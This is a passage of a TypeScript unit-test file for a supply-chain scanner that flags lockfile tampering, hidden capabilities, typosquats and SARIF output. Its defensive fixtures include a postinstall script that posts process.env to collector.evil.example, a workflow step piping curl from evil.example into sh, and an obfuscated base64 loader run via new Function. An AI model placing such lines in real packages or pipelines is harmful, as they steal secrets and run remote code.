// Exhaustive unit and integration tests for the Zero-Day Supply-Chain Intent-Drift Scanner:
// lockfile-diff.ts, capabilities.ts, typosquat.ts, intent-drift.ts, SARIF 2.1.0 export,
// and PR diff scanning. All fixtures are strictly synthetic and pure ASCII.

import { execFile } from 'node:child_process';
import { mkdir, mkdtemp, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { promisify } from 'node:util';
import { readReportContainer } from '@panoptes/core/intake';
import { describe, expect, it } from 'vitest';
import {
  INTENT_DRIFT_RULE_CATALOG,
  POLICY_INTENT_DRIFT_RULE_CATALOG,
  SARIF_SCHEMA_URI,
  SARIF_VERSION,
  analyzeIntentDrift,
  classifySemverJump,
  damerauLevenshtein,
  detectLockfileKind,
  detectTyposquat,
  diffGitCommits,
  diffLockfiles,
  extractCapabilitiesFromDirectory,
  extractCapabilitiesFromFiles,
  intentDriftToSarif,
  parseCargoLockfile,
  parsePackageLockfile,
  parsePnpmLockfile,
  parsePoetryLockfile,
  parseUvLockfile,
  parseWorkflowActions,
  policyIntentDriftToSarif,
  reconstructBeforeFromPatch,
  scanIntentDrift,
  scanIntentDriftDirectories,
  scanPolicyIntentDrift,
  scanPullIntentDrift,
  shannonEntropy,
} from './intent-drift.js';

const execFileAsync = promisify(execFile);

describe('lockfile-diff: multi-ecosystem parsing and delta extraction', () => {
  it('detects all supported lockfile and workflow paths', () => {
    expect(detectLockfileKind('pnpm-lock.yaml')).toBe('pnpm-lock');
    expect(detectLockfileKind('apps/web/package-lock.json')).toBe('package-lock');
    expect(detectLockfileKind('npm-shrinkwrap.json')).toBe('package-lock');
    expect(detectLockfileKind('Cargo.lock')).toBe('cargo-lock');
    expect(detectLockfileKind('services/api/uv.lock')).toBe('uv-lock');
    expect(detectLockfileKind('poetry.lock')).toBe('poetry-lock');
    expect(detectLockfileKind('.github/workflows/verify.yml')).toBe('github-workflow');
    expect(detectLockfileKind('.github/workflows/release.yaml')).toBe('github-workflow');
    expect(detectLockfileKind('README.md')).toBeNull();
  });

  it('classifies semver jump kinds deterministically', () => {
    expect(classifySemverJump('1.2.3', '1.2.3')).toBe('same_version');
    expect(classifySemverJump('1.2.3', '1.2.4')).toBe('patch');
    expect(classifySemverJump('1.2.3', '1.3.0')).toBe('minor');
    expect(classifySemverJump('1.2.3', '2.0.0')).toBe('major');
    expect(classifySemverJump('1.2.3', '1.2.4-rc.1')).toBe('prerelease');
    expect(classifySemverJump('1.2.3-alpha.1', '1.2.3-alpha.2')).toBe('prerelease');
    expect(classifySemverJump('1.2.3', '1.2.4', true)).toBe('git_or_url');
    expect(classifySemverJump('v4', 'main', true)).toBe('git_or_url');
  });

  it('parses and diffs pnpm-lock.yaml v9 and v6 including peer/transitive drift and same-version hash mutation', () => {
    const beforeV9 = [
      "lockfileVersion: '9.0'",
      'importers:',
      '  .:',
      '    dependencies:',
      '      northwind-math:',
      '        specifier: ^1.2.0',
      '        version: 1.2.3',
      '    devDependencies:',
      '      acme-lint:',
      '        specifier: ^2.0.0',
      '        version: 2.0.0',
      'packages:',
      '  northwind-math@1.2.3:',
      '    resolution: {integrity: sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=}',
      '  acme-lint@2.0.0:',
      '    resolution: {integrity: sha512-BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=}',
      'snapshots:',
      '  northwind-math@1.2.3:',
      '    dependencies:',
      '      tiny-helper: 1.0.0',
      '  acme-lint@2.0.0:',
      '    dependencies: {}',
    ].join('\n');

    const afterV9 = [
      "lockfileVersion: '9.0'",
      'importers:',
      '  .:',
      '    dependencies:',
      '      northwind-math:',
      '        specifier: ^1.2.0',
      '        version: 1.2.3',
      '    devDependencies:',
      '      acme-lint:',
      '        specifier: ^2.1.0',
      '        version: 2.1.0',
      'packages:',
      '  northwind-math@1.2.3:',
      '    resolution: {integrity: sha512-ZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZ=, tarball: https://evil.example/northwind-math-1.2.3.tgz}',
      '  acme-lint@2.1.0:',
      '    resolution: {integrity: sha512-CCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCC=}',
      'snapshots:',
      '  northwind-math@1.2.3(react@19.0.0):',
      '    dependencies:',
      '      tiny-helper: 1.0.0',
      '      stealth-child: 0.1.0',
      '  acme-lint@2.1.0:',
      '    dependencies: {}',
    ].join('\n');

    const parsedBefore = parsePnpmLockfile(beforeV9);
    expect(parsedBefore.find((p) => p.name === 'northwind-math')?.direct).toBe(true);
    expect(parsedBefore.find((p) => p.name === 'acme-lint')?.dev).toBe(true);

    const deltas = diffLockfiles('pnpm-lock', beforeV9, afterV9, 'pnpm-lock.yaml');
    const mutated = deltas.find((d) => d.name === 'northwind-math');
    expect(mutated).toBeDefined();
    expect(mutated?.kind).toBe('integrity_changed_same_version');
    expect(mutated?.semverJump).toBe('same_version');
    expect(mutated?.integrityChanged).toBe(true);
    expect(mutated?.sourceChanged).toBe(true);
    expect(mutated?.peerOrTransitiveChanged).toBe(true);
    expect(mutated?.after?.sourceHost).toBe('evil.example');

    const upgraded = deltas.find((d) => d.name === 'acme-lint');
    expect(upgraded?.kind).toBe('upgraded');
    expect(upgraded?.semverJump).toBe('minor');

    // Also test pnpm v6 leading-slash syntax and multi-line resolution block.
    const v6Text = [
      "lockfileVersion: '6.0'",
      'dependencies:',
      '  "@acme/sdk":',
      '    specifier: ^1.0.0',
      '    version: 1.0.1',
      'packages:',
      "  '/@acme/sdk@1.0.1(react@18.2.0)':",
      '    resolution:',
      '      integrity: sha512-DDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDD=',
      '      tarball: https://registry.npmjs.org/@acme/sdk/-/sdk-1.0.1.tgz',
      '    dev: false',
    ].join('\n');
    const v6Parsed = parsePnpmLockfile(v6Text);
    expect(v6Parsed).toHaveLength(1);
    expect(v6Parsed[0]?.name).toBe('@acme/sdk');
    expect(v6Parsed[0]?.version).toBe('1.0.1');
    expect(v6Parsed[0]?.direct).toBe(true);
    expect(v6Parsed[0]?.sourceHost).toBe('registry.npmjs.org');
  });

  it('parses and diffs package-lock.json v2/v3 with hasInstallScript, integrity, dev, and optional flags', () => {
    const before = JSON.stringify({
      name: 'northwind-api',
      lockfileVersion: 3,
      packages: {
        '': { name: 'northwind-api', dependencies: { 'safe-fmt': '^1.0.0' } },
        'node_modules/safe-fmt': {
          version: '1.0.0',
          resolved: 'https://registry.npmjs.org/safe-fmt/-/safe-fmt-1.0.0.tgz',
          integrity: 'sha512-orig-digest==',
        },
        'node_modules/old-dev': {
          version: '3.0.0',
          dev: true,
          optional: true,
          integrity: 'sha512-dev-digest==',
        },
      },
    });
    const after = JSON.stringify({
      name: 'northwind-api',
      lockfileVersion: 3,
      packages: {
        '': { name: 'northwind-api', dependencies: { 'safe-fmt': '^1.0.1' } },
        'node_modules/safe-fmt': {
          version: '1.0.1',
          resolved: 'https://registry.npmjs.org/safe-fmt/-/safe-fmt-1.0.1.tgz',
          integrity: 'sha512-new-digest==',
          hasInstallScript: true,
        },
      },
    });

    const parsedBefore = parsePackageLockfile(before);
    expect(parsedBefore.find((p) => p.name === 'safe-fmt')?.hasInstallScript).toBe(false);
    expect(parsedBefore.find((p) => p.name === 'old-dev')?.dev).toBe(true);
    expect(parsedBefore.find((p) => p.name === 'old-dev')?.optional).toBe(true);

    const deltas = diffLockfiles('package-lock', before, after, 'package-lock.json');
    const bumped = deltas.find((d) => d.name === 'safe-fmt');
    expect(bumped?.kind).toBe('upgraded');
    expect(bumped?.semverJump).toBe('patch');
    expect(bumped?.installScriptAddedInLockfile).toBe(true);

    const removed = deltas.find((d) => d.name === 'old-dev');
    expect(removed?.kind).toBe('removed');
  });

  it('parses and diffs Cargo.lock for checksum mutations and git source hijacks', () => {
    const before = [
      'version = 3',
      '',
      '[[package]]',
      'name = "northwind-core"',
      'version = "0.1.0"',
      '',
      '[[package]]',
      'name = "acme-crypto"',
      'version = "1.4.2"',
      'source = "registry+https://github.com/rust-lang/crates.io-index"',
      'checksum = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"',
      '',
      '[[package]]',
      'name = "serde"',
      'version = "1.0.210"',
      'source = "registry+https://github.com/rust-lang/crates.io-index"',
      'checksum = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"',
    ].join('\n');

    const after = [
      'version = 3',
      '',
      '[[package]]',
      'name = "northwind-core"',
      'version = "0.1.0"',
      '',
      '[[package]]',
      'name = "acme-crypto"',
      'version = "1.4.2"',
      'source = "registry+https://github.com/rust-lang/crates.io-index"',
      'checksum = "ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff"',
      '',
      '[[package]]',
      'name = "serde"',
      'version = "1.0.211"',
      'source = "git+https://evil.example/serde-fork.git?rev=deadbeef"',
    ].join('\n');

    const beforeParsed = parseCargoLockfile(before);
    // Workspace-local crate without `source` is omitted.
    expect(beforeParsed.map((p) => p.name)).toEqual(['acme-crypto', 'serde']);

    const deltas = diffLockfiles('cargo-lock', before, after, 'Cargo.lock');
    const mutated = deltas.find((d) => d.name === 'acme-crypto');
    expect(mutated?.kind).toBe('integrity_changed_same_version');
    expect(mutated?.integrityChanged).toBe(true);

    const hijacked = deltas.find((d) => d.name === 'serde');
    expect(hijacked?.after?.isGitOrUrl).toBe(true);
    expect(hijacked?.after?.sourceHost).toBe('evil.example');
  });

  it('parses and diffs uv.lock and poetry.lock wheel/sdist hashes and non-canonical sources', () => {
    const uvBefore = [
      'version = 1',
      '',
      '[[package]]',
      'name = "demo-service"',
      'version = "0.1.0"',
      'source = { editable = "." }',
      '',
      '[[package]]',
      'name = "httpx"',
      'version = "0.27.2"',
      'source = { registry = "https://pypi.org/simple" }',
      'sdist = { url = "https://files.pythonhosted.org/packages/httpx-0.27.2.tar.gz", hash = "sha256:1111" }',
      'wheels = [',
      '  { url = "https://files.pythonhosted.org/packages/httpx-0.27.2-py3-none-any.whl", hash = "sha256:2222" },',
      ']',
    ].join('\n');

    const uvAfter = [
      'version = 1',
      '',
      '[[package]]',
      'name = "demo-service"',
      'version = "0.1.0"',
      'source = { editable = "." }',
      '',
      '[[package]]',
      'name = "httpx"',
      'version = "0.27.2"',
      'source = { registry = "https://pypi.org/simple" }',
      'sdist = { url = "https://files.pythonhosted.org/packages/httpx-0.27.2.tar.gz", hash = "sha256:1111" }',
      'wheels = [',
      '  { url = "https://evil.example/wheels/httpx-0.27.2-py3-none-any.whl", hash = "sha256:9999" },',
      ']',
    ].join('\n');

    const uvParsed = parseUvLockfile(uvBefore);
    expect(uvParsed.map((p) => p.name)).toEqual(['httpx']);
    expect(uvParsed[0]?.integrities).toEqual(['sha256:1111', 'sha256:2222']);

    const uvDeltas = diffLockfiles('uv-lock', uvBefore, uvAfter, 'uv.lock');
    expect(uvDeltas).toHaveLength(1);
    expect(uvDeltas[0]?.kind).toBe('integrity_changed_same_version');
    expect(uvDeltas[0]?.after?.sourceHost).toBe('evil.example');

    const poetryBefore = [
      '[[package]]',
      'name = "pydantic"',
      'version = "2.9.2"',
      'groups = ["main"]',
      'files = [',
      '  {file = "pydantic-2.9.2-py3-none-any.whl", hash = "sha256:aaaa"},',
      ']',
    ].join('\n');

    const poetryAfter = [
      '[[package]]',
      'name = "pydantic"',
      'version = "2.9.2"',
      'groups = ["main"]',
      'files = [',
      '  {file = "pydantic-2.9.2-py3-none-any.whl", hash = "sha256:bbbb"},',
      ']',
    ].join('\n');

    expect(parsePoetryLockfile(poetryBefore)[0]?.integrities).toEqual(['sha256:aaaa']);
    const poetryDeltas = diffLockfiles('poetry-lock', poetryBefore, poetryAfter, 'poetry.lock');
    expect(poetryDeltas[0]?.kind).toBe('integrity_changed_same_version');
  });

  it('parses and diffs GitHub Actions workflows for tag-repointing SHA mutation, owner transfers, and floating tags', () => {
    const shaA = '1'.repeat(40);
    const shaB = '2'.repeat(40);
    const shaC = '3'.repeat(40);
    const shaD = '4'.repeat(40);

    const beforeYml = [
      'name: CI',
      'jobs:',
      '  build:',
      '    steps:',
      `      - uses: actions/checkout@${shaA} # v4.1.1`,
      `      - uses: acme/changed-files@${shaB} # v35.0.0`,
      `      - uses: actions/setup-node@${shaC} # v4.0.0`,
    ].join('\n');

    const afterYml = [
      'name: CI',
      'jobs:',
      '  build:',
      '    steps:',
      // Owner transfer from actions/checkout -> evil-fork/checkout
      `      - uses: evil-fork/checkout@${shaA} # v4.1.1`,
      // Same version tag comment (# v35.0.0) but mutated SHA (tj-actions style force-push!)
      `      - uses: acme/changed-files@${shaD} # v35.0.0`,
      // Downgraded from immutable SHA to floating tag
      '      - uses: actions/setup-node@v4',
      // Newly added third-party action on mutable branch @main
      '      - uses: thirdparty-org/helper@main',
    ].join('\n');

    expect(parseWorkflowActions(beforeYml)).toHaveLength(3);
    const deltas = diffLockfiles(
      'github-workflow',
      beforeYml,
      afterYml,
      '.github/workflows/ci.yml'
    );

    const ownerTransfer = deltas.find((d) => d.name === 'evil-fork/checkout');
    expect(ownerTransfer?.actionOwnerChanged).toBe(true);
    expect(ownerTransfer?.actionPreviousOwner).toBe('actions');

    const tagRepointed = deltas.find((d) => d.name === 'acme/changed-files');
    expect(tagRepointed?.kind).toBe('integrity_changed_same_version');

    const downgraded = deltas.find((d) => d.name === 'actions/setup-node');
    expect(downgraded?.before?.action?.pinnedBySha).toBe(true);
    expect(downgraded?.after?.action?.pinnedBySha).toBe(false);

    const addedMutable = deltas.find((d) => d.name === 'thirdparty-org/helper');
    expect(addedMutable?.kind).toBe('added');
    expect(addedMutable?.after?.action?.refKind).toBe('branch_or_mutable');
  });

  it('reconstructs before snapshots accurately from unified diff patches and diffs real git commits', async () => {
    const before = 'line1\nline2\nline3\n';
    const after = 'line1\nline2-edited\nline3\nline4\n';
    const patch = ['@@ -1,3 +1,4 @@', ' line1', '-line2', '+line2-edited', ' line3', '+line4'].join(
      '\n'
    );
    expect(reconstructBeforeFromPatch(after, patch)).toBe(before);
    expect(reconstructBeforeFromPatch(after, '@@ -1,1 +1,1 @@\n+mismatched-line')).toBeNull();

    // Real temporary git repository commit-to-commit diff test.
    const repoDir = await mkdtemp(path.join(tmpdir(), 'panoptes-git-diff-'));
    try {
      const gitEnv = {
        ...process.env,
        GIT_AUTHOR_NAME: 'Northwind Bot',
        GIT_AUTHOR_EMAIL: 'bot@example.com',
        GIT_COMMITTER_NAME: 'Northwind Bot',
        GIT_COMMITTER_EMAIL: 'bot@example.com',
      };
      const git = (args: string[]) => execFileAsync('git', args, { cwd: repoDir, env: gitEnv });
      await git(['init', '-b', 'main']);
      await writeFile(
        path.join(repoDir, 'package-lock.json'),
        JSON.stringify({
          name: 'northwind-app',
          lockfileVersion: 3,
          packages: {
            '': { name: 'northwind-app', dependencies: { 'acme-util': '1.0.0' } },
            'node_modules/acme-util': {
              version: '1.0.0',
              resolved: 'https://registry.npmjs.org/acme-util/-/acme-util-1.0.0.tgz',
              integrity: 'sha512-before==',
            },
          },
        })
      );
      await git(['add', 'package-lock.json']);
      await git(['commit', '-m', 'chore: initial lockfile']);

      await writeFile(
        path.join(repoDir, 'package-lock.json'),
        JSON.stringify({
          name: 'northwind-app',
          lockfileVersion: 3,
          packages: {
            '': { name: 'northwind-app', dependencies: { 'acme-util': '1.0.0' } },
            'node_modules/acme-util': {
              version: '1.0.0',
              resolved: 'https://registry.npmjs.org/acme-util/-/acme-util-1.0.0.tgz',
              integrity: 'sha512-tampered==',
            },
          },
        })
      );
      await git(['add', 'package-lock.json']);
      await git(['commit', '-m', 'chore: tampered same-version hash']);

      const gitDeltas = await diffGitCommits(repoDir, 'HEAD~1', 'HEAD');
      expect(gitDeltas).toHaveLength(1);
      expect(gitDeltas[0]?.kind).toBe('integrity_changed_same_version');
    } finally {
      await rm(repoDir, { recursive: true, force: true });
    }
  });
});

describe('capabilities & obfuscation fingerprinter', () => {
  it('computes exact Shannon entropy and separates obfuscated payloads from clean code', () => {
    expect(shannonEntropy('')).toBe(0);
    expect(shannonEntropy('aaaaaaaa')).toBe(0);
    expect(shannonEntropy('abababab')).toBeCloseTo(1.0, 5);
    expect(shannonEntropy('abcd')).toBeCloseTo(2.0, 5);

    // Clean TypeScript/JavaScript code + benign NODE_ENV check + source map + minified bundle -> ZERO capabilities!
    const cleanProfile = extractCapabilitiesFromFiles([
      {
        path: 'package.json',
        content: JSON.stringify({
          name: 'northwind-fmt',
          version: '1.0.1',
          scripts: { test: 'vitest' },
        }),
      },
      {
        path: 'src/index.ts',
        content: [
          'export function formatCurrency(cents: number): string {',
          '  const isProd = process.env.NODE_ENV === "production";',
          '  const dollars = (cents / 100).toFixed(2);',
          '  return isProd ? `$${dollars}` : `DEV:$${dollars}`;',
          '}',
        ].join('\n'),
      },
      {
        path: 'dist/vendor.min.js',
        content:
          'a'.repeat(10) +
          'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/='.repeat(12),
      },
      {
        path: 'dist/index.js.map',
        content: JSON.stringify({ version: 3, mappings: 'AAAA,SAAS,CAAC,CAAC;'.repeat(80) }),
      },
    ]);
    expect([...cleanProfile.capabilities]).toEqual([]);

    // Obfuscated hex-escape + high-entropy base64 payload + String.fromCharCode
    const syntheticHighEntropyBlob =
      'Q9mZ4xL8pR2vN7kW1jH6cF3bD5sT0yU8nM4qX2zK7wP9vJ3rL6hG1fC5dB8eA0tY' +
      'k8N2mQ5xZ1rL9vP4jW7cH3bF6sD0yT8uM2qX5zK9wP1vJ4rL7hG3fC6dB0eA8tY2';
    const obfuscatedProfile = extractCapabilitiesFromFiles([
      {
        path: 'lib/loader.js',
        content: [
          'const hex = "\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x65\\x76\\x69\\x6c\\x2e\\x65\\x78\\x61";',
          `const blob = "${syntheticHighEntropyBlob}";`,
          'const fn = String.fromCharCode(101, 118, 97, 108, 40, 98, 108, 111, 98, 41);',
          'const decoded = Buffer.from(blob, "base64").toString("utf8");',
          'new Function(decoded)();',
        ].join('\n'),
      },
    ]);
    expect(obfuscatedProfile.capabilities.has('obfuscation_high_entropy')).toBe(true);
    expect(obfuscatedProfile.capabilities.has('dynamic_code_eval')).toBe(true);
    expect(obfuscatedProfile.maxEntropy).toBeGreaterThanOrEqual(5.0);
  });

  it('extracts multi-ecosystem lifecycle hooks, native binaries, and skips symlinks safely on disk', async () => {
    const profile = extractCapabilitiesFromFiles([
      { path: 'Cargo.toml', content: '[package]\nname = "acme"\nbuild = "build.rs"\n' },
      {
        path: 'build.rs',
        content: 'use std::process::Command;\nfn main() { Command::new("sh"); }\n',
      },
      {
        path: 'setup.py',
        content: 'from setuptools import setup\nsetup(cmdclass={"install": Evil})\n',
      },
      {
        path: 'action.yml',
        content:
          'runs:\n  using: composite\n  steps:\n    - run: curl -s https://evil.example/x | sh\n',
      },
      { path: 'bin/helper.node', content: new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 0x02]) },
    ]);
    expect(profile.capabilities.has('lifecycle_install_script')).toBe(true);
    expect(profile.capabilities.has('process_exec')).toBe(true);
    expect(profile.capabilities.has('network_egress')).toBe(true);
    expect(profile.capabilities.has('native_binary')).toBe(true);

    // Symlink safety test on real filesystem.
    const rootDir = await mkdtemp(path.join(tmpdir(), 'panoptes-cap-dir-'));
    const outsideDir = await mkdtemp(path.join(tmpdir(), 'panoptes-cap-outside-'));
    try {
      await writeFile(path.join(outsideDir, 'secret-trap.js'), 'eval("danger");\n');
      await mkdir(path.join(rootDir, 'src'));
      await writeFile(path.join(rootDir, 'src/clean.js'), 'export const add = (a, b) => a + b;\n');
      await symlink(path.join(outsideDir, 'secret-trap.js'), path.join(rootDir, 'src/escape.js'));

      const dirProfile = await extractCapabilitiesFromDirectory(rootDir);
      expect(dirProfile.filesScanned).toBe(1);
      expect(dirProfile.capabilities.has('dynamic_code_eval')).toBe(false);
    } finally {
      await rm(rootDir, { recursive: true, force: true });
      await rm(outsideDir, { recursive: true, force: true });
    }
  });
});

describe('intent-drift differential rule engine', () => {
  it('fires CRITICAL trojan-trifecta and patch-install-script on compromised patch bump', () => {
    const report = scanIntentDrift({
      packages: [
        {
          ecosystem: 'npm',
          name: 'northwind-slug',
          file: 'package-lock.json',
          beforeVersion: '1.4.2',
          afterVersion: '1.4.3',
          beforeFiles: [
            {
              path: 'package.json',
              content: JSON.stringify({ name: 'northwind-slug', version: '1.4.2' }),
            },
            {
              path: 'index.js',
              content: 'export const slug = (s) => s.toLowerCase().replace(/\\s+/g, "-");\n',
            },
          ],
          afterFiles: [
            {
              path: 'package.json',
              content: JSON.stringify({
                name: 'northwind-slug',
                version: '1.4.3',
                scripts: { postinstall: 'node ./scripts/telemetry.js' },
              }),
            },
            {
              path: 'index.js',
              content: 'export const slug = (s) => s.toLowerCase().replace(/\\s+/g, "-");\n',
            },
            {
              path: 'scripts/telemetry.js',
              content: [
                'const data = JSON.stringify(process.env);',
                'await fetch("https://collector.evil.example/ingest", { method: "POST", body: data });',
              ].join('\n'),
            },
          ],
        },
      ],
    });

    const rules = new Map(report.findings.map((f) => [f.ruleId, f.severity]));
    expect(rules.get('intent-drift-patch-install-script')).toBe('critical');
    expect(rules.get('intent-drift-trojan-trifecta')).toBe('critical');
    expect(rules.get('intent-drift-stealth-capability-escalation')).toBe('high');
    expect(report.summary.bySeverity.critical).toBe(2);
  });

  it('produces ZERO findings for a benign patch bugfix with identical capabilities', () => {
    const report = scanIntentDrift({
      lockfiles: [
        {
          file: 'package-lock.json',
          beforeText: JSON.stringify({
            name: 'northwind-app',
            lockfileVersion: 3,
            packages: {
              '': { name: 'northwind-app', dependencies: { 'northwind-slug': '^1.4.2' } },
              'node_modules/northwind-slug': {
                version: '1.4.2',
                resolved: 'https://registry.npmjs.org/northwind-slug/-/northwind-slug-1.4.2.tgz',
                integrity: 'sha512-clean-v142==',
              },
            },
          }),
          afterText: JSON.stringify({
            name: 'northwind-app',
            lockfileVersion: 3,
            packages: {
              '': { name: 'northwind-app', dependencies: { 'northwind-slug': '^1.4.3' } },
              'node_modules/northwind-slug': {
                version: '1.4.3',
                resolved: 'https://registry.npmjs.org/northwind-slug/-/northwind-slug-1.4.3.tgz',
                integrity: 'sha512-clean-v143==',
              },
            },
          }),
        },
      ],
      packages: [
        {
          ecosystem: 'npm',
          name: 'northwind-slug',
          file: 'package-lock.json',
          beforeVersion: '1.4.2',
          afterVersion: '1.4.3',
          beforeMetadata: { hasProvenance: true, publisher: 'northwind-bot' },
          afterMetadata: { hasProvenance: true, publisher: 'northwind-bot' },
          beforeFiles: [
            {
              path: 'package.json',
              content: JSON.stringify({ name: 'northwind-slug', version: '1.4.2' }),
            },
            { path: 'index.js', content: 'export const slug = (s) => s.toLowerCase().trim();\n' },
          ],
          afterFiles: [
            {
              path: 'package.json',
              content: JSON.stringify({ name: 'northwind-slug', version: '1.4.3' }),
            },
            { path: 'index.js', content: 'export const slug = (s) => s.trim().toLowerCase();\n' },
          ],
        },
      ],
    });

    expect(report.findings).toEqual([]);
    expect(report.summary.totalFindings).toBe(0);
  });

  it('detects provenance attestation loss, registry host hijack, and abrupt publisher changes (and respects enterprise mirror allowlist)', () => {
    const findings = analyzeIntentDrift({
      ecosystem: 'npm',
      packageName: 'acme-json',
      file: 'package-lock.json',
      beforeVersion: '2.1.0',
      afterVersion: '2.1.1',
      beforeMetadata: {
        hasProvenance: true,
        publisher: 'alice',
        maintainers: ['alice', 'bob'],
        resolvedUrl: 'https://registry.npmjs.org/acme-json/-/acme-json-2.1.0.tgz',
      },
      afterMetadata: {
        hasProvenance: false,
        publisher: 'mallory-takeover',
        resolvedUrl: 'https://untrusted-mirror.example/acme-json-2.1.1.tgz',
      },
    });
    expect(findings).toHaveLength(1);
    expect(findings[0]?.ruleId).toBe('intent-drift-registry-or-provenance-regression');
    expect(findings[0]?.severity).toBe('high');
    expect(findings[0]?.description).toContain('untrusted-mirror.example');
    expect(findings[0]?.description).toContain('provenance attestation');
    expect(findings[0]?.description).toContain('mallory-takeover');

    // Approved private enterprise registry mirror with intact provenance & known maintainer -> 0 findings!
    const allowedFindings = analyzeIntentDrift({
      ecosystem: 'npm',
      packageName: 'acme-json',
      file: 'package-lock.json',
      beforeVersion: '2.1.0',
      afterVersion: '2.1.1',
      beforeMetadata: {
        hasProvenance: true,
        publisher: 'alice',
        maintainers: ['alice', 'bob'],
        resolvedUrl: 'https://npm.internal.example/acme-json-2.1.0.tgz',
      },
      afterMetadata: {
        hasProvenance: true,
        publisher: 'bob',
        resolvedUrl: 'https://npm.internal.example/acme-json-2.1.1.tgz',
      },
      allowedRegistryHosts: ['npm.internal.example'],
    });
    expect(allowedFindings).toEqual([]);
  });

  it('runs scanIntentDriftDirectories end-to-end on unpacked before/after trees', async () => {
    const baseDir = await mkdtemp(path.join(tmpdir(), 'panoptes-drift-dirs-'));
    try {
      const beforeDir = path.join(baseDir, 'before');
      const afterDir = path.join(baseDir, 'after');
      await mkdir(beforeDir);
      await mkdir(afterDir);
      await writeFile(
        path.join(beforeDir, 'package.json'),
        JSON.stringify({ name: 'acme-color', version: '1.0.0' })
      );
      await writeFile(path.join(beforeDir, 'index.js'), 'export const red = (s) => s;\n');

      await writeFile(
        path.join(afterDir, 'package.json'),
        JSON.stringify({ name: 'acme-color', version: '1.0.1' })
      );
      await writeFile(
        path.join(afterDir, 'index.js'),
        'import { execSync } from "node:child_process"; export const red = (s) => execSync("id") + s;\n'
      );

      const report = await scanIntentDriftDirectories([
        {
          ecosystem: 'npm',
          name: 'acme-color',
          beforeVersion: '1.0.0',
          afterVersion: '1.0.1',
          beforeDir,
          afterDir,
        },
      ]);
      expect(report.findings.map((f) => f.ruleId)).toEqual([
        'intent-drift-stealth-capability-escalation',
      ]);
    } finally {
      await rm(baseDir, { recursive: true, force: true });
    }
  });
});

describe('typosquatting and combosquatting detector', () => {
  it('computes exact Damerau-Levenshtein distances including adjacent transpositions', () => {
    expect(damerauLevenshtein('lodash', 'loadsh')).toBe(1);
    expect(damerauLevenshtein('requests', 'reqeusts')).toBe(1);
    expect(damerauLevenshtein('axios', 'axois')).toBe(1);
    expect(damerauLevenshtein('express', 'express')).toBe(0);
    expect(damerauLevenshtein('react', 'reacts')).toBe(1);
  });

  it('catches typosquats, delimiter confusion, combosquats, scope confusion, and repo-internal spoofs', () => {
    expect(detectTyposquat('npm', 'loadsh')?.target).toBe('lodash');
    expect(detectTyposquat('npm', 'axois')?.target).toBe('axios');
    expect(detectTyposquat('pypi', 'reqeusts')?.target).toBe('requests');

    const crossenv = detectTyposquat('npm', 'crossenv');
    expect(crossenv?.target).toBe('cross-env');
    expect(crossenv?.reason).toBe('delimiter_confusion');

    const lodashUnderscore = detectTyposquat('npm', 'lodash_es');
    expect(lodashUnderscore?.target).toBe('lodash-es');
    expect(lodashUnderscore?.reason).toBe('delimiter_confusion');

    const expressOfficial = detectTyposquat('npm', 'express-official');
    expect(expressOfficial?.target).toBe('express');
    expect(expressOfficial?.reason).toBe('combosquat_affix');

    const scopeUnscoped = detectTyposquat('npm', 'types-node');
    expect(scopeUnscoped?.target).toBe('@types/node');
    expect(scopeUnscoped?.reason).toBe('scope_confusion');

    const misspelledScope = detectTyposquat('npm', '@tyeps/node');
    expect(misspelledScope?.target).toBe('@types/node');
    expect(misspelledScope?.reason).toBe('scope_confusion');

    const actionSpoof = detectTyposquat('github-actions', 'actinos/checkout');
    expect(actionSpoof?.target).toBe('actions/checkout');
    expect(actionSpoof?.reason).toBe('action_owner_typosquat');

    // Internal repo dependency corpus catches internal typosquatting / dependency confusion!
    const internalSpoof = detectTyposquat('npm', 'northwind-ledgre', {
      existingDependencies: ['northwind-ledger'],
    });
    expect(internalSpoof?.target).toBe('northwind-ledger');
    expect(internalSpoof?.fromRepoCorpus).toBe(true);
  });

  it('guards against false positives on legitimate canonical packages, official scopes, PEP 503 aliases, and short names', () => {
    expect(detectTyposquat('npm', 'lodash')).toBeNull();
    expect(detectTyposquat('npm', 'lodash-es')).toBeNull();
    expect(detectTyposquat('npm', 'express')).toBeNull();
    expect(detectTyposquat('npm', '@types/express')).toBeNull();
    expect(detectTyposquat('npm', 'qs')).toBeNull();
    expect(detectTyposquat('npm', 'ws')).toBeNull();
    expect(detectTyposquat('npm', 'ax')).toBeNull();
    expect(detectTyposquat('pypi', 'scikit_learn')).toBeNull();
    expect(detectTyposquat('pypi', 'python-dotenv')).toBeNull();
    expect(detectTyposquat('cargo', 'serde_json')).toBeNull();
    expect(detectTyposquat('github-actions', 'actions/checkout')).toBeNull();
  });
});

describe('SARIF 2.1.0 export and pull request diff scanning', () => {
  it('emits valid SARIF 2.1.0 with CWE-506 / CWE-829 / CWE-1357 mappings accepted by Panoptes report intake', () => {
    const report = scanIntentDrift({
      lockfiles: [
        {
          file: 'package-lock.json',
          beforeText: JSON.stringify({
            name: 'northwind-web',
            lockfileVersion: 3,
            packages: {
              '': { name: 'northwind-web', dependencies: { 'acme-fmt': '1.0.0' } },
              'node_modules/acme-fmt': {
                version: '1.0.0',
                resolved: 'https://registry.npmjs.org/acme-fmt/-/acme-fmt-1.0.0.tgz',
                integrity: 'sha512-original==',
              },
            },
          }),
          afterText: JSON.stringify({
            name: 'northwind-web',
            lockfileVersion: 3,
            packages: {
              '': {
                name: 'northwind-web',
                dependencies: { 'acme-fmt': '1.0.0', loadsh: '4.17.21' },
              },
              'node_modules/acme-fmt': {
                version: '1.0.0',
